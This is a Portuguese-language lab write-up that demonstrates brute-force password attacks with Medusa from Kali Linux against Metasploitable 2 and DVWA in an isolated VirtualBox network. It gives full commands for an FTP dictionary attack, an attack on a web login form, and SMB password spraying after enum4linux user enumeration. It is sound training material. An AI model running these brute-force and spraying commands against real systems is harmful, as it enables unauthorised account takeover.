# Simulando Ataques de Força Bruta de Senhas com Medusa e Kali Linux

Projeto prático de simulação de ataques de força bruta contra os protocolos **FTP** (transferência de arquivos), **HTTP** (formulário web — DVWA) e **SMB** (compartilhamento de recursos), utilizando **Kali Linux** e a ferramenta **Medusa** contra uma máquina intencionalmente vulnerável (**Metasploitable 2**).

> ⚠️ **Aviso legal e ético:** todos os testes foram realizados em ambiente local, isolado e controlado (rede *host-only* no VirtualBox), contra máquinas criadas propositalmente para fins educacionais. Nenhum sistema de terceiros foi acessado. As técnicas aqui descritas não devem ser aplicadas contra sistemas sem autorização explícita.

---

## 📖 O que é um ataque de força bruta

Um ataque de força bruta é uma técnica que utiliza tentativa e erro — geralmente automatizada — para descobrir credenciais de login, chaves de criptografia ou recursos ocultos de um sistema. Em vez de explorar uma falha de código, o atacante explora a fraqueza humana de usar senhas previsíveis.

Algumas variações comuns:

- **Força bruta simples** — tentativas manuais ou lógicas (datas, sequências óbvias).
- **Ataque de dicionário** — uso de listas de palavras comuns como possíveis senhas.
- **Ataque híbrido** — dicionário combinado com variações (números, maiúsculas, substituição de caracteres).
- **Password spraying** — testa poucas senhas comuns contra muitos usuários, evitando bloqueio de conta por excesso de tentativas em uma única conta.
- **Força bruta reversa** — parte de uma senha já conhecida (ex: vazada em outro incidente) e tenta associá-la a vários usuários.

Neste projeto, os ataques de FTP e DVWA seguem o modelo de dicionário/força bruta tradicional, enquanto o ataque a SMB segue o modelo de *password spraying*.

---

## 🧪 Ambiente de testes

| Componente | Função |
|---|---|
| Kali Linux | Máquina atacante |
| Metasploitable 2 | Alvo vulnerável (FTP, SMB) |
| DVWA | Alvo vulnerável (formulário web) |
| VirtualBox — rede *host-only* | Isola o laboratório do restante da rede/internet |

### Configuração inicial

1. Instalar o Kali Linux e o Metasploitable 2 no VirtualBox.
2. Criar um snapshot do Metasploitable antes de iniciar os testes, para poder restaurar o estado da máquina em caso de falha:
   `Máquina → Criar Snapshot → nome e descrição → OK`
3. Acessar o Metasploitable com o login padrão (`msfadmin` / `msfadmin`).
4. Descobrir o IP da máquina vulnerável:
   ```bash
   ifconfig
   ```
   (anotar o endereço da linha `inet addr`)
5. No Kali, confirmar que há comunicação com o alvo:
   ```bash
   ping -c 3 192.168.56.101
   ```

> **Meus IPs reais:** Kali → `192.168.56.100` · Metasploitable → `192.168.56.101`
> *(preencha com os IPs das suas VMs)*

---

## 🎯 Cenário 1 — Força bruta em FTP

**Objetivo:** auditar um servidor FTP potencialmente mal configurado.

**1. Enumeração de serviços e portas abertas:**
```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```
`-sV` identifica a versão do serviço rodando em cada porta.

**2. Confirmando que o FTP está ativo** (tentativa de conexão manual, sem credenciais):
```bash
ftp 192.168.56.101
```
Como ainda não temos usuário/senha, partimos para o ataque de força bruta.

**3. Criando as wordlists:**
```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

**4. Executando o ataque com Medusa:**
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```
`-t 6` define 6 threads simultâneas, acelerando o ataque.

**Resultado (meu teste):**
```
ACCOUNT FOUND: [ftp] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

Credencial válida encontrada: `msfadmin` / `msfadmin`.

**5. Validando o acesso manualmente:**
```bash
ftp 192.168.56.101
# login com a credencial encontrada
```

---

## 🎯 Cenário 2 — Automação de tentativas em formulário web (DVWA)

**Objetivo:** demonstrar como um formulário de login sem proteção contra automação pode ser comprometido.

**1. Identificando os parâmetros do formulário:**

No navegador do Kali, acessar `http://192.168.56.101/dvwa/login.php`, abrir as ferramentas de desenvolvedor (`F12`) → aba **Network** → filtrar por requisições `POST` → inspecionar os nomes dos campos enviados (`username`, `password`, `Login`) e a mensagem exibida em caso de falha.

**2. Criando as wordlists** (reaproveitando `users.txt` e `pass.txt` do cenário anterior, ou criando novas).

**3. Executando o ataque com Medusa:**
```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```
As tentativas corretas aparecem marcadas com `SUCCESS` na saída.

**Resultado (meu teste):**
```
ACCOUNT FOUND: [http] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (FORM-HTTP)]
```

Credencial válida encontrada: `msfadmin` / `msfadmin`.

**4. Validando o acesso:** login manual no DVWA com a credencial encontrada.

---

## 🎯 Cenário 3 — Password spraying em SMB com enumeração de usuários

**Objetivo:** enumerar usuários válidos via SMB e testar senhas comuns contra vários deles (reduzindo o risco de bloqueio por conta).

**1. Enumeração de usuários:**
```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
less enum4_output.txt
```
Usuários com nomes genéricos ou RID expostos tendem a ser os alvos mais vulneráveis.

**2. Criando as wordlists:**
```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

**3. Executando o password spraying com Medusa:**
```bash
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```
- `-U` → usuários descobertos na enumeração
- `-P` → senhas comuns
- `-M smbnt` → módulo SMB
- `-t 2` → 2 threads simultâneas (usuários testados em paralelo)
- `-T 50` → até 50 hosts em paralelo

**Resultado (meu teste):**
```
ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS]
```

Credencial válida encontrada: `msfadmin` / `msfadmin`.

**4. Validando o acesso:**
```bash
smbclient -L //192.168.56.101 -U msfadmin
```

---